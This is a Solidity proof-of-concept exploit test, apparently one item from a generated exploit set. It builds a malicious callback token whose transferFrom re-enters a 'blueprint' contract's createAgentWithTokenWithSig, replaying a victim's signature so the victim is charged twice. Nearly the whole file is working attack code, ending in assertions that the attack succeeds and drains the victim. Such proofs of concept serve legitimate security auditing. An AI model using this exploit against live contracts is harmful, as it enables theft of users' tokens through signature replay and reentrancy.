// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract CallbackToken_366_L10_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public blueprint;
    bytes32 public projectId;
    string public base64Proposal;
    string public serverURL;
    address public privateWorker;
    bytes public sig;
    bool public armed;
    bool public reentered;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function setAttack(
        address _bp,
        bytes32 _pid,
        string memory _prop,
        string memory _url,
        address _pw,
        bytes memory _sig
    ) external {
        blueprint = _bp;
        projectId = _pid;
        base64Proposal = _prop;
        serverURL = _url;
        privateWorker = _pw;
        sig = _sig;
        armed = true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        if (armed && !reentered) {
            reentered = true;
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature(
                    "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                    projectId, base64Proposal, privateWorker, serverURL, address(this), sig
                )
            );
            require(ok, "reentry failed");
        }
        return true;
    }
}

contract Exploit_366_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        CallbackToken_366_L10_r1 cb = new CallbackToken_366_L10_r1();
        _measureToken(address(cb));

        blueprint.addPaymentAddress(address(cb));
        blueprint.setCreateAgentTokenCost(address(cb), 100e18);

        cb.mint(victim, 1000e18);
        vm.prank(victim);
        cb.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project1");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        cb.setAttack(address(blueprint), pid, prop, url, address(0), sig);

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
                pid, prop, address(0), url, address(cb), sig
            )
        );
        assertTrue(ok, "attack should succeed");
        assertEq(cb.balanceOf(victim), 1000e18 - 200e18, "victim should lose 2x cost");
    }
}
